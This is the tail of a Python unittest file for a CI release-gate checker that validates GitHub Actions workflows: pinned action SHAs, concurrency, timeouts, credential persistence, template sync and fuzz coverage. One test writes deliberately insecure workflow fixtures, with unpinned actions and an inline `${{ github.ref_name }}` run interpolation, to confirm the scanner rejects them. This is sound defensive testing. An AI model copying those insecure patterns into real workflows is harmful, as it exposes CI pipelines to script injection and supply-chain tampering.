    def test_check_release_workflows_detects_template_drift(self) -> None:
        self.assertEqual(gate.validate_workflow_template_sync(REPO_ROOT), [])
        with tempfile.TemporaryDirectory(prefix="wf-tpl-drift-") as tmp:
            fake = Path(tmp)
            (fake / ".github" / "workflows").mkdir(parents=True)
            (fake / "tools" / "ci-templates").mkdir(parents=True)
            (fake / ".github" / "workflows" / "ci.yml").write_text("name: A\n", encoding="utf-8")
            (fake / "tools" / "ci-templates" / "ci.yml").write_text("name: B\n", encoding="utf-8")
            (fake / ".github" / "workflows" / "extra.yaml").write_text("name: X\n", encoding="utf-8")
            (fake / "tools" / "ci-templates" / "extra.yaml").write_text("name: Y\n", encoding="utf-8")
            errs = gate.validate_workflow_template_sync(fake)
            self.assertEqual(len(errs), 2)
            self.assertTrue(any("ci.yml" in e for e in errs))
            self.assertTrue(any("extra.yaml" in e for e in errs))

    def test_release_concurrency_group_normalizes_v_prefix_and_rejects_legacy_expr(self) -> None:
        rel_data = gate.load_workflow_yaml(
            REPO_ROOT / ".github" / "workflows" / "windows-cpp-release.yml"
        )
        self.assertEqual(
            gate.validate_release_concurrency("windows-cpp-release.yml", rel_data),
            [],
        )
        self.assertEqual(
            gate.validate_release_concurrency("windows-cpp-release.yaml", rel_data),
            [],
        )

        # 负向：旧版未归一化表达式 inputs.version || github.ref_name 必须被拒绝
        legacy_wf = {
            "concurrency": {
                "group": "windows-cpp-release-${{ inputs.version || github.ref_name }}",
                "cancel-in-progress": False,
            }
        }
        legacy_errors = gate.validate_release_concurrency("windows-cpp-release.yml", legacy_wf)
        self.assertTrue(legacy_errors)
        self.assertTrue(any("unnormalized" in e or "mismatch" in e for e in legacy_errors))

        # 负向：cancel-in-progress 为 true 或缺失必须被拒绝
        bad_cancel_wf = {
            "concurrency": {
                "group": rel_data["concurrency"]["group"],
                "cancel-in-progress": True,
            }
        }
        cancel_errors = gate.validate_release_concurrency("windows-cpp-release.yml", bad_cancel_wf)
        self.assertTrue(any("cancel-in-progress" in e for e in cancel_errors))

    def test_dual_yaml_extension_security_scan_and_ci_yaml_syntax_glob(self) -> None:
        with tempfile.TemporaryDirectory(prefix="wf-yaml-ext-") as tmp:
            fake = Path(tmp)
            wf_dir = fake / ".github" / "workflows"
            cmake_dir = fake / "Cpp" / "island-core"
            wf_dir.mkdir(parents=True)
            cmake_dir.mkdir(parents=True)
            (cmake_dir / "CMakeLists.txt").write_text(
                "add_executable(sample_test tests/sample.cpp)\nadd_test(NAME sample COMMAND sample_test)\n",
                encoding="utf-8",
            )
            # 故意在 .yaml 和 .YAML 中放入未固定 SHA 的 action 与内联 run 插值
            (wf_dir / "unsafe-lower.yaml").write_text(
                "name: BadLower\njobs:\n  j:\n    runs-on: ubuntu-latest\n    steps:\n"
                "      - uses: actions/checkout@v4\n"
                "      - name: Inject\n        run: echo ${{ github.ref_name }}\n",
                encoding="utf-8",
            )
            (wf_dir / "UNSAFE-UPPER.YAML").write_text(
                "name: BadUpper\njobs:\n  j:\n    runs-on: ubuntu-latest\n    steps:\n"
                "      - uses: actions/setup-python@main\n",
                encoding="utf-8",
            )
            passed, errs = gate.run_all_checks(fake)
            self.assertFalse(passed)
            joined = "\n".join(errs)
            self.assertIn("unsafe-lower.yaml", joined)
            self.assertIn("UNSAFE-UPPER.YAML", joined)

        ci_data = gate.load_workflow_yaml(REPO_ROOT / ".github" / "workflows" / "ci.yml")
        yaml_step = gate._find_step(
            ci_data,
            "lint-and-python-tests",
            "Validate repository YAML files (workflows, templates, pre-commit and manifests)",
        )
        self.assertIsNotNone(yaml_step)
        assert yaml_step is not None
        yaml_run = str(yaml_step.get("run") or "")
        self.assertIn("*.yml", yaml_run)
        self.assertIn("*.yaml", yaml_run)
        self.assertIn("safe_load_all", yaml_run)

    def test_ci_cpp_jobs_use_pinned_sccache_and_linux_ubsan_runs_all_tests(self) -> None:
        ci_data = gate.load_workflow_yaml(REPO_ROOT / ".github" / "workflows" / "ci.yml")
        jobs = ci_data["jobs"]

        # 确认三个 C++ Job 均配置了 40 位 SHA 固定的 sccache-action 与统计输出，且移除了失效 Ninja 缓存
        for job_id in ("cpp-release-build-and-test", "cpp-asan-build-and-test", "cpp-linux-ubsan"):
            job = jobs[job_id]
            steps = job.get("steps") or []
            sccache_steps = [
                s for s in steps
                if isinstance(s, dict) and str(s.get("uses") or "").startswith("mozilla-actions/sccache-action@")
            ]
            self.assertEqual(len(sccache_steps), 1, f"{job_id} missing sccache-action step")
            self.assertRegex(
                str(sccache_steps[0]["uses"]),
                r"\Amozilla-actions/sccache-action@[0-9a-f]{40}\Z",
            )
            stats_steps = [
                s for s in steps
                if isinstance(s, dict) and "sccache --show-stats" in str(s.get("run") or "")
            ]
            self.assertEqual(len(stats_steps), 1, f"{job_id} missing sccache --show-stats step")
            self.assertIn("always()", str(stats_steps[0].get("if") or ""))
            for s in steps:
                if isinstance(s, dict) and str(s.get("uses") or "").startswith("actions/cache@"):
                    self.assertNotIn("cpp-release-build", str((s.get("with") or {}).get("path", "")))

        # 确认 Linux UBSan 不再排除 ai_session_routing
        ubsan_steps = jobs["cpp-linux-ubsan"].get("steps") or []
        ctest_run = "\n".join(str(s.get("run") or "") for s in ubsan_steps if isinstance(s, dict))
        self.assertIn("ctest", ctest_run)
        self.assertNotIn("--exclude-regex", ctest_run)
        self.assertNotIn("ai_session_routing", ctest_run)

    def test_release_timeout_bounds_and_dual_workflow_alignment(self) -> None:
        rel_data = gate.load_workflow_yaml(
            REPO_ROOT / ".github" / "workflows" / "windows-cpp-release.yml"
        )
        mir_data = gate.load_workflow_yaml(
            REPO_ROOT / ".github" / "workflows" / "publish-release-mirrors.yml"
        )
        self.assertEqual(
            gate.validate_release_timeout_alignment(
                {"windows-cpp-release": rel_data, "publish-release-mirrors": mir_data}
            ),
            [],
        )

        # 验证边界值：1 与 900 允许，0、901、非整数、缺失均拒绝
        for ok_val in ("1", "300", "900"):
            with self.subTest(ok_tag_sync=ok_val):
                errs = gate._validate_bounded_timeout_env(
                    "synthetic.yml",
                    "mirror-gitcode",
                    "Publish to GitCode mirror",
                    {"DOTISLE_TAG_SYNC_TIMEOUT": ok_val},
                    "DOTISLE_TAG_SYNC_TIMEOUT",
                    gate.MAX_TAG_SYNC_TIMEOUT_SECONDS,
                )
                self.assertEqual(errs, [])

        for bad_val in ("", "0", "-5", "901", "abc", None):
            with self.subTest(bad_tag_sync=bad_val):
                env = {} if bad_val is None else {"DOTISLE_TAG_SYNC_TIMEOUT": bad_val}
                errs = gate._validate_bounded_timeout_env(
                    "synthetic.yml",
                    "mirror-gitcode",
                    "Publish to GitCode mirror",
                    env,
                    "DOTISLE_TAG_SYNC_TIMEOUT",
                    gate.MAX_TAG_SYNC_TIMEOUT_SECONDS,
                )
                self.assertEqual(len(errs), 1)

        # 模拟双发布工作流超时参数漂移必须被拦截
        import copy

        drifted = copy.deepcopy(rel_data)
        gitcode_step = gate._find_step(drifted, "mirror-gitcode", "Publish to GitCode mirror")
        assert gitcode_step is not None
        gitcode_step["env"]["DOTISLE_TAG_SYNC_TIMEOUT"] = "300"
        drift_errors = gate.validate_release_timeout_alignment(
            {"windows-cpp-release": drifted, "publish-release-mirrors": mir_data}
        )
        self.assertEqual(len(drift_errors), 1)
        self.assertIn("DOTISLE_TAG_SYNC_TIMEOUT", drift_errors[0])

    def test_windows_cpp_release_supports_preflight_only_three_state_dry_run(self) -> None:
        rel_data = gate.load_workflow_yaml(
            REPO_ROOT / ".github" / "workflows" / "windows-cpp-release.yml"
        )
        triggers = rel_data.get("on") or rel_data.get(True) or {}
        inputs = triggers.get("workflow_dispatch", {}).get("inputs", {})
        self.assertIn("preflight_only", inputs)
        self.assertEqual(inputs["preflight_only"].get("type"), "boolean")
        self.assertIs(inputs["preflight_only"].get("default"), False)

        dry_run_step = gate._find_step(rel_data, "build", "Run release mirror dry-run preflight")
        self.assertIsNotNone(dry_run_step)
        assert dry_run_step is not None
        self.assertIn("inputs.preflight_only", str(dry_run_step.get("if", "")))
        self.assertIn("--dry-run", str(dry_run_step.get("run", "")))

        for job_id in ("release", "mirror-gitee", "mirror-gitcode", "release-summary"):
            self.assertIn("!inputs.preflight_only", str(rel_data["jobs"][job_id].get("if", "")))

    def test_node24_action_pins_enforced_and_node20_shas_rejected(self) -> None:
        workflows_dir = REPO_ROOT / ".github" / "workflows"
        for wf_path in sorted(workflows_dir.glob("*.yml")):
            data = gate.load_workflow_yaml(wf_path)
            self.assertEqual(
                gate.validate_node24_action_pins(wf_path.name, data),
                [],
                f"{wf_path.name} contains non-Node24 action pins",
            )

        legacy_wf = {
            "jobs": {
                "build": {
                    "steps": [
                        {
                            "name": "Legacy checkout",
                            "uses": "actions/checkout@11d5960a326750d5838078e36cf38b85af677262",
                        },
                        {
                            "name": "Legacy cache",
                            "uses": "actions/cache@0057852bfaa89a56745cba8c7296529d2fc39830",
                        },
                        {
                            "name": "Legacy setup-python",
                            "uses": "actions/setup-python@a26af69be951a213d495a4c3e4e4022e16d87065",
                        },
                    ]
                }
            }
        }
        errs = gate.validate_node24_action_pins("legacy.yml", legacy_wf)
        self.assertEqual(len(errs), 3)
        self.assertTrue(all("Node.js 20" in e for e in errs))

    def test_gitcode_post_publish_verification_requires_gitcode_token_env(self) -> None:
        for wf_name in ("windows-cpp-release.yml", "publish-release-mirrors.yml"):
            with self.subTest(workflow=wf_name):
                data = gate.load_workflow_yaml(REPO_ROOT / ".github" / "workflows" / wf_name)
                self.assertEqual(gate.validate_release_env_hardening(wf_name, data), [])

                step = gate._find_step(data, "mirror-gitcode", "Anonymous GitCode post-publish verification")
                self.assertIsNotNone(step)
                assert step is not None
                step.pop("env", None)
                errs = gate.validate_release_env_hardening(wf_name, data)
                self.assertTrue(
                    any("GITCODE_TOKEN" in e and "Anonymous GitCode post-publish verification" in e for e in errs),
                    msg=str(errs),
                )

    def test_all_checkout_steps_require_persist_credentials_false(self) -> None:
        workflows_dir = REPO_ROOT / ".github" / "workflows"
        for wf_path in sorted(workflows_dir.glob("*.yml")):
            data = gate.load_workflow_yaml(wf_path)
            self.assertEqual(
                gate.validate_checkout_persist_credentials(wf_path.name, data),
                [],
                msg=f"{wf_path.name} has checkout without persist-credentials: false",
            )

        bad_wf = {
            "jobs": {
                "build": {
                    "steps": [
                        {"uses": "actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1"},
                        {
                            "name": "Explicit true",
                            "uses": "actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1",
                            "with": {"persist-credentials": True},
                        },
                    ]
                }
            }
        }
        errs = gate.validate_checkout_persist_credentials("bad.yml", bad_wf)
        self.assertEqual(len(errs), 2)
        self.assertTrue(all("persist-credentials: false" in e for e in errs))

    def test_ci_requires_standalone_workflow_and_package_manifest_gates(self) -> None:
        ci_data = gate.load_workflow_yaml(REPO_ROOT / ".github" / "workflows" / "ci.yml")
        self.assertEqual(gate.validate_ci_required_gates("ci.yml", ci_data), [])

        stripped_ci = {
            "jobs": {
                "lint-and-python-tests": {
                    "steps": [{"name": "Only ruff", "run": "ruff check --config ruff.toml ."}]
                }
            }
        }
        errs = gate.validate_ci_required_gates("ci.yml", stripped_ci)
        self.assertEqual(len(errs), 2)
        self.assertTrue(any("check_release_workflows.py" in e for e in errs))
        self.assertTrue(any("generate_package_manifests.py --check" in e for e in errs))

    def test_go_fuzz_discovery_covers_all_targets_and_rejects_omission(self) -> None:
        discovered = gate.discover_go_fuzz_targets(REPO_ROOT)
        self.assertGreaterEqual(len(discovered), 8)
        self.assertIn("FuzzValidateBackupDataFiles", discovered)

        for wf_name in ("ci.yml", "windows-cpp-release.yml"):
            with self.subTest(workflow=wf_name):
                data = gate.load_workflow_yaml(REPO_ROOT / ".github" / "workflows" / wf_name)
                self.assertEqual(gate.validate_go_fuzz_coverage(wf_name, data, REPO_ROOT), [])

        omitted_ci = {
            "jobs": {
                "go-test-and-build": {
                    "steps": [
                        {
                            "name": "Hardcoded 7 fuzz targets",
                            "run": (
                                "go test -run='^$' -fuzz=^FuzzTbLyricsfile$ ./lyrics\n"
                                "go test -run='^$' -fuzz=^FuzzParseJSON$ ./lyrics\n"
                                "go test -run='^$' -fuzz=^FuzzTbScoreAndVariants$ ./lyrics\n"
                                "go test -run='^$' -fuzz=^FuzzPreviewAndPlainHTML$ ./mailbox\n"
                                "go test -run='^$' -fuzz=^FuzzValidateAccount$ ./mailbox\n"
                                "go test -run='^$' -fuzz=^FuzzLocalAPICommandPayload$ ./localapi\n"
                                "go test -run='^$' -fuzz=^FuzzParseJSONStrictAndBackupValidation$ ./prefs\n"
                            ),
                        }
                    ]
                }
            }
        }
        errs = gate.validate_go_fuzz_coverage("ci.yml", omitted_ci, REPO_ROOT)
        self.assertEqual(len(errs), 1)
        self.assertIn("FuzzValidateBackupDataFiles", errs[0])

    def test_workflow_template_sync_and_real_package_manifests_check(self) -> None:
        self.assertEqual(gate.validate_workflow_template_sync(REPO_ROOT), [])

        with tempfile.TemporaryDirectory(prefix="tpl-drift-") as tmp:
            fake = Path(tmp)
            (fake / ".github" / "workflows").mkdir(parents=True)
            (fake / "tools" / "ci-templates").mkdir(parents=True)
            (fake / ".github" / "workflows" / "ci.yml").write_text("name: A\n", encoding="utf-8")
            (fake / "tools" / "ci-templates" / "ci.yml").write_text("name: B\n", encoding="utf-8")
            drift = gate.validate_workflow_template_sync(fake)
            self.assertEqual(len(drift), 1)
            self.assertIn("ci.yml", drift[0])

        proc = subprocess.run(
            [sys.executable, str(REPO_ROOT / "tools" / "generate_package_manifests.py"), "--check", "--repo-root", str(REPO_ROOT)],
            capture_output=True,
            text=True,
            check=False,
        )
        self.assertEqual(proc.returncode, 0, msg=f"stdout={proc.stdout}\nstderr={proc.stderr}")


if __name__ == "__main__":
    unittest.main()
